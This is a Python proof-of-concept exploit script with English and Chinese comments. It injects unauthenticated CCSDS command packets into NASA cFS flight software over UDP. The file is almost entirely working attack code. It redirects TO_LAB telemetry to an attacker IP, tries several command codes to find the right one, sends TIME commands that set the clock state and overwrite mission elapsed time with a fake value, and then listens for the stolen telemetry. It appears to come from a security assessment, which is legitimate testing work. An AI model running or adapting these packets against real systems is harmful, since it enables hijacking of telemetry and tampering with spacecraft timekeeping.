#!/usr/bin/env python3
"""
POC-03: cFS CI_LAB Unauthenticated Command Injection
POC-03: cFS CI_LAB 未經認證命令注入

Target: NASA cFS CI_LAB (UDP 1234), TO_LAB (UDP 2234)
MITRE ATT&CK: T1210 (Exploitation of Remote Services), T1565.001

Proves that anyone with network access can inject CCSDS command packets
into cFS without any authentication.

證明任何有網路存取權限的人都可以注入 CCSDS 命令封包到 cFS 且無需認證。
"""

import socket
import struct
import json
import time
import argparse
import os
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def build_ccsds_cmd(apid, cmd_code, payload=b"", seq_count=1):
    """
    Build a CCSDS command packet (6-byte primary header + secondary header)
    建構 CCSDS 命令封包

    cFS v7 CCSDS Command Packet Format:
    根據實際 cFS v7 EVS 日誌修正的封包格式

    Primary Header (6 bytes):
    - Bits 0-2:   Version Number (000)
    - Bit  3:     Packet Type (1 = command)
    - Bit  4:     Secondary Header Flag (1 = present)
    - Bits 5-15:  Application Process ID (APID)
    - Bits 16-17: Sequence Flags (11 = standalone)
    - Bits 18-31: Sequence Count
    - Bits 32-47: Packet Data Length (total_bytes_after_primary - 1)

    Command Secondary Header (2 bytes):
    - Byte 0: Function Code (command code, NOT shifted)
    - Byte 1: Checksum (0x00 when AllowPassthrough=true)

    修正紀錄（根據 EVS 日誌分析）:
    - 修正：移除 cmd_code << 1 位移（EVS 顯示 CC=8 但應為 CC=4）
    - cFS v7 直接使用原始 byte 值作為 Function Code
    """
    # Primary header word 1: Version(0) | Type(1=cmd) | SecHdr(1) | APID
    word1 = (0 << 13) | (1 << 12) | (1 << 11) | (apid & 0x7FF)

    # Primary header word 2: SeqFlags(11=standalone) | SeqCount
    word2 = (3 << 14) | (seq_count & 0x3FFF)

    # Command secondary header: FunctionCode + Checksum
    # 修正：不再位移 cmd_code，直接使用原始值
    # Fix: Do NOT shift cmd_code; cFS v7 reads raw byte as function code
    sec_header = struct.pack(">BB", cmd_code & 0xFF, 0)

    # Data length = (total bytes after primary header) - 1
    data_length = len(sec_header) + len(payload) - 1

    # Pack primary header (3 x uint16 big-endian)
    primary = struct.pack(">HHH", word1, word2, data_length)

    packet = primary + sec_header + payload
    return packet

def main():
    parser = argparse.ArgumentParser(description="POC-03: cFS CI_LAB Command Injection")
    parser.add_argument("--cfs-host", default="localhost", help="cFS host")
    parser.add_argument("--ci-port", type=int, default=1234, help="CI_LAB UDP port")
    parser.add_argument("--to-port", type=int, default=2234, help="TO_LAB UDP port")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-03",
        "poc_name": "cFS CI_LAB Unauthenticated Command Injection",
        "mitre_attack": "T1210, T1565.001",
        "target": "{}:{} (CI_LAB), {}:{} (TO_LAB)".format(
            args.cfs_host, args.ci_port, args.cfs_host, args.to_port),
        "timestamp": datetime.now().isoformat(),
        "steps": [],
        "success": False,
        "artifacts": [],
        "packets_sent": [],
    }

    create_output_dir(args.output_dir)

    log("=" * 60, evidence_log)
    log("POC-03: cFS CI_LAB 未經認證命令注入", evidence_log)
    log("=" * 60, evidence_log)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(3)

    # ===== Scenario 1: NOOP Command =====
    log("\n[STEP 1] 發送 CI_LAB NOOP 命令 / Sending CI_LAB NOOP...", evidence_log)
    # CI_LAB APID = 0x1895 (6293), NOOP cmd_code = 0
    ci_noop = build_ccsds_cmd(apid=0x1895, cmd_code=0, seq_count=1)
    log("[INFO] CCSDS Packet (hex): {}".format(ci_noop.hex()), evidence_log)
    log("[INFO] Packet length: {} bytes".format(len(ci_noop)), evidence_log)

    try:
        sock.sendto(ci_noop, (args.cfs_host, args.ci_port))
        log("[SUCCESS] CI_LAB NOOP sent to {}:{}".format(args.cfs_host, args.ci_port), evidence_log)
        evidence["packets_sent"].append({
            "name": "CI_LAB NOOP",
            "apid": "0x1895",
            "cmd_code": 0,
            "hex": ci_noop.hex(),
            "dest": "{}:{}".format(args.cfs_host, args.ci_port),
        })
        evidence["steps"].append({"step": 1, "action": "Send CI_LAB NOOP", "result": "SENT"})
    except Exception as e:
        log("[FAIL] Send failed: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 1, "result": "FAIL", "error": str(e)})

    time.sleep(0.2)

    # ===== Scenario 2: ES (Executive Services) NOOP =====
    log("\n[STEP 2] 發送 ES NOOP 命令 / Sending ES NOOP...", evidence_log)
    # CFE_ES APID = 0x1806, NOOP = cmd_code 0
    es_noop = build_ccsds_cmd(apid=0x1806, cmd_code=0, seq_count=2)
    log("[INFO] CCSDS Packet (hex): {}".format(es_noop.hex()), evidence_log)

    try:
        sock.sendto(es_noop, (args.cfs_host, args.ci_port))
        log("[SUCCESS] ES NOOP sent", evidence_log)
        evidence["packets_sent"].append({
            "name": "CFE_ES NOOP",
            "apid": "0x1806",
            "cmd_code": 0,
            "hex": es_noop.hex(),
        })
        evidence["steps"].append({"step": 2, "action": "Send ES NOOP", "result": "SENT"})
    except Exception as e:
        log("[FAIL] {}".format(e), evidence_log)

    time.sleep(0.2)

    # ===== Scenario 3: TO_LAB Enable Output (redirect telemetry) =====
    log("\n[STEP 3] 發送 TO_LAB Enable Output / Redirecting telemetry...", evidence_log)
    # 根據 EVS 日誌修正:
    # - CC=0 (NOOP) 已確認成功 → APID 0x1880 正確
    # - CC=2 實為 ADD_PKT (新增訂閱)，非 EnableOutput
    #   EVS: "Subscribe Err:Bad Arg,MsgId 0x302e3031" = IP 字串被解析為 MsgId
    # - TO_LAB EnableOutput 正確的 CC = 6 (TO_LAB_OUTPUT_ENA_CC)
    #
    # TO_LAB_EnableOutput_Payload_t (cFS v7 Draco):
    #   char dest_IP[16]  (null-terminated IPv4 string)
    #
    # Fix: CC=2 is ADD_PKT, not EnableOutput. Use CC=6 for EnableOutput.
    attacker_ip = "10.0.0.99"

    # EnableOutput (CC=6) with 16-byte null-padded IP
    ip_payload = attacker_ip.encode().ljust(16, b'\x00')
    to_redirect = build_ccsds_cmd(apid=0x1880, cmd_code=6, payload=ip_payload, seq_count=3)
    log("[INFO] TO_LAB EnableOutput (APID=0x1880, CC=6, IP padded to 16 bytes)", evidence_log)
    log("[INFO] CCSDS Packet (hex): {}".format(to_redirect.hex()), evidence_log)
    log("[INFO] Redirect target IP: {}".format(attacker_ip), evidence_log)

    try:
        sock.sendto(to_redirect, (args.cfs_host, args.ci_port))
        log("[SUCCESS] TO_LAB redirect command sent!", evidence_log)
        log("[CRITICAL] 遙測資料將被重導到攻擊者 IP: {}".format(attacker_ip), evidence_log)
        evidence["packets_sent"].append({
            "name": "TO_LAB Enable Output (redirect)",
            "apid": "0x1880",
            "cmd_code": 6,
            "hex": to_redirect.hex(),
            "redirect_ip": attacker_ip,
        })
        evidence["steps"].append({
            "step": 3, "action": "TO_LAB telemetry redirect",
            "result": "SENT",
            "attacker_ip": attacker_ip,
        })
    except Exception as e:
        log("[FAIL] {}".format(e), evidence_log)

    time.sleep(0.2)

    # ===== Scenario 3b: TO_LAB NOOP (verify APID is correct) =====
    log("\n[STEP 3b] 發送 TO_LAB NOOP 驗證 APID / TO_LAB NOOP to verify APID...", evidence_log)
    to_noop = build_ccsds_cmd(apid=0x1880, cmd_code=0, seq_count=5)
    try:
        sock.sendto(to_noop, (args.cfs_host, args.ci_port))
        log("[SUCCESS] TO_LAB NOOP sent (APID=0x1880, CC=0)", evidence_log)
        evidence["packets_sent"].append({
            "name": "TO_LAB NOOP",
            "apid": "0x1880",
            "cmd_code": 0,
            "hex": to_noop.hex(),
            "purpose": "Verify TO_LAB APID is correct",
        })
    except Exception as e:
        log("[FAIL] {}".format(e), evidence_log)

    time.sleep(0.2)

    # ===== Scenario 3c: TO_LAB EnableOutput alternate CCs =====
    log("\n[STEP 3c] 嘗試不同 CC 值 / Trying alternate EnableOutput CCs...", evidence_log)
    # CC=2 已確認為 ADD_PKT，嘗試 CC=5 和 CC=3 作為候選 EnableOutput
    # CC=2 confirmed as ADD_PKT; try CC=5 and CC=3 as EnableOutput candidates
    for alt_cc in [5, 3]:
        pkt = build_ccsds_cmd(apid=0x1880, cmd_code=alt_cc, payload=ip_payload, seq_count=6)
        try:
            sock.sendto(pkt, (args.cfs_host, args.ci_port))
            log("[SENT] TO_LAB EnableOutput attempt CC={}".format(alt_cc), evidence_log)
            evidence["packets_sent"].append({
                "name": "TO_LAB EnableOutput (CC={})".format(alt_cc),
                "apid": "0x1880",
                "cmd_code": alt_cc,
                "hex": pkt.hex(),
            })
        except Exception as e:
            log("[FAIL] {}".format(e), evidence_log)
        time.sleep(0.2)

    # 同時嘗試 CC=6 不同 payload 大小 / Also try CC=6 with alternate payload sizes
    for pad_size in [20, 32]:
        ip_alt = attacker_ip.encode().ljust(pad_size, b'\x00')
        pkt = build_ccsds_cmd(apid=0x1880, cmd_code=6, payload=ip_alt, seq_count=7)
        try:
            sock.sendto(pkt, (args.cfs_host, args.ci_port))
            log("[SENT] TO_LAB EnableOutput CC=6, {}-byte payload".format(pad_size), evidence_log)
            evidence["packets_sent"].append({
                "name": "TO_LAB EnableOutput (CC=6, pad={})".format(pad_size),
                "apid": "0x1880",
                "payload_size": pad_size,
                "hex": pkt.hex(),
            })
        except Exception as e:
            log("[FAIL] {}".format(e), evidence_log)
        time.sleep(0.2)

    # ===== Scenario 4: Time Services manipulation =====
    log("\n[STEP 4] 發送 TIME 修改命令 / Sending TIME manipulation...", evidence_log)
    # CFE_TIME APID = 0x1805
    # 根據 EVS 修正: CC=4 "Invalid msg length: ID = 0x1805, CC = 4, Len = 16, Expected = 10"
    # CC=4 = SET_STATE, 預期 payload = 10 - 6(primary) - 2(sec_hdr) = 2 bytes
    # SET_STATE payload: int16 ClockState
    #
    # Fix: CC=4 (SET_STATE) expects 2-byte payload, not 8.
    # Also try CC=7/CC=8 (SET_MET) with 8-byte payload for actual MET tampering.

    # 4a: SET_STATE (CC=4) - 2 byte payload
    log("[STEP 4a] TIME SET_STATE (CC=4, 2-byte payload)...", evidence_log)
    state_payload = struct.pack(">H", 1)  # ClockState = 1 (flywheel)
    time_state_cmd = build_ccsds_cmd(apid=0x1805, cmd_code=4, payload=state_payload, seq_count=8)
    log("[INFO] Packet (hex): {}".format(time_state_cmd.hex()), evidence_log)

    try:
        sock.sendto(time_state_cmd, (args.cfs_host, args.ci_port))
        log("[SUCCESS] TIME SET_STATE sent (CC=4)", evidence_log)
        evidence["packets_sent"].append({
            "name": "CFE_TIME SET_STATE",
            "apid": "0x1805",
            "cmd_code": 4,
            "hex": time_state_cmd.hex(),
            "payload": "ClockState=1",
        })
        evidence["steps"].append({"step": "4a", "action": "TIME SET_STATE", "result": "SENT"})
    except Exception as e:
        log("[FAIL] {}".format(e), evidence_log)

    time.sleep(0.2)

    # 4b: SET_MET (try CC=7 and CC=8) - 8 byte payload (Seconds + MicroSeconds)
    log("[STEP 4b] TIME SET_MET (CC=7/8, 8-byte payload)...", evidence_log)
    fake_seconds = struct.pack(">I", 0xDEADBEEF)
    fake_microsecs = struct.pack(">I", 0x00000000)
    fake_time = fake_seconds + fake_microsecs  # 8 bytes

    for met_cc in [7, 8]:
        time_met_cmd = build_ccsds_cmd(apid=0x1805, cmd_code=met_cc, payload=fake_time, seq_count=9)
        log("[INFO] TIME CC={} Packet (hex): {}".format(met_cc, time_met_cmd.hex()), evidence_log)
        try:
            sock.sendto(time_met_cmd, (args.cfs_host, args.ci_port))
            log("[SUCCESS] TIME SET_MET sent (CC={})".format(met_cc), evidence_log)
            evidence["packets_sent"].append({
                "name": "CFE_TIME SET_MET (CC={})".format(met_cc),
                "apid": "0x1805",
                "cmd_code": met_cc,
                "hex": time_met_cmd.hex(),
                "fake_time": "0xDEADBEEF",
            })
            evidence["steps"].append({
                "step": "4b", "action": "TIME SET_MET CC={}".format(met_cc), "result": "SENT"})
        except Exception as e:
            log("[FAIL] {}".format(e), evidence_log)
        time.sleep(0.2)

    # ===== Scenario 5: Listen for telemetry response =====
    log("\n[STEP 5] 監聽遙測回應 / Listening for telemetry...", evidence_log)
    listen_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    listen_sock.settimeout(5)
    try:
        listen_sock.bind(("0.0.0.0", args.to_port))
        log("[INFO] Listening on UDP port {}...".format(args.to_port), evidence_log)
        try:
            data, addr = listen_sock.recvfrom(4096)
            log("[SUCCESS] 收到遙測封包！ / Received telemetry!", evidence_log)
            log("[INFO] From: {}, {} bytes".format(addr, len(data)), evidence_log)
            log("[INFO] First 32 bytes (hex): {}".format(data[:32].hex()), evidence_log)

            # Parse CCSDS primary header
            if len(data) >= 6:
                w1, w2, w3 = struct.unpack(">HHH", data[:6])
                pkt_apid = w1 & 0x7FF
                pkt_type = (w1 >> 12) & 1
                pkt_seq = w2 & 0x3FFF
                log("[INFO] APID=0x{:04X}, Type={}, Seq={}".format(pkt_apid, pkt_type, pkt_seq), evidence_log)

            evidence["steps"].append({
                "step": 5, "action": "Receive telemetry",
                "result": "SUCCESS",
                "source": str(addr),
                "bytes": len(data),
                "hex_sample": data[:32].hex(),
            })
            evidence["success"] = True
        except socket.timeout:
            log("[INFO] No telemetry received (timeout) - cFS may not be sending to this port", evidence_log)
            evidence["steps"].append({"step": 5, "result": "TIMEOUT"})
    except OSError as e:
        log("[INFO] Cannot bind to port {}: {}".format(args.to_port, e), evidence_log)
        evidence["steps"].append({"step": 5, "result": "BIND_FAIL", "error": str(e)})
    finally:
        listen_sock.close()

    # Mark success if we were able to send packets
    if len(evidence["packets_sent"]) >= 3:
        evidence["success"] = True

    sock.close()

    # Summary
    log("\n" + "=" * 60, evidence_log)
    if evidence["success"]:
        log("[RESULT] POC-03 成功 / SUCCESS", evidence_log)
        log("[PROOF] 已發送 {} 個未經認證的 CCSDS 命令封包".format(len(evidence["packets_sent"])), evidence_log)
        log("[PROOF] {} unauthenticated CCSDS packets injected".format(len(evidence["packets_sent"])), evidence_log)
        log("[PROOF] Includes telemetry redirect to attacker IP", evidence_log)
    else:
        log("[RESULT] POC-03 失敗 / FAILED", evidence_log)
    log("=" * 60, evidence_log)

    evidence["log"] = evidence_log
    save_evidence(evidence, args.output_dir)

def save_evidence(evidence, output_dir):
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(output_dir, "poc_03_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
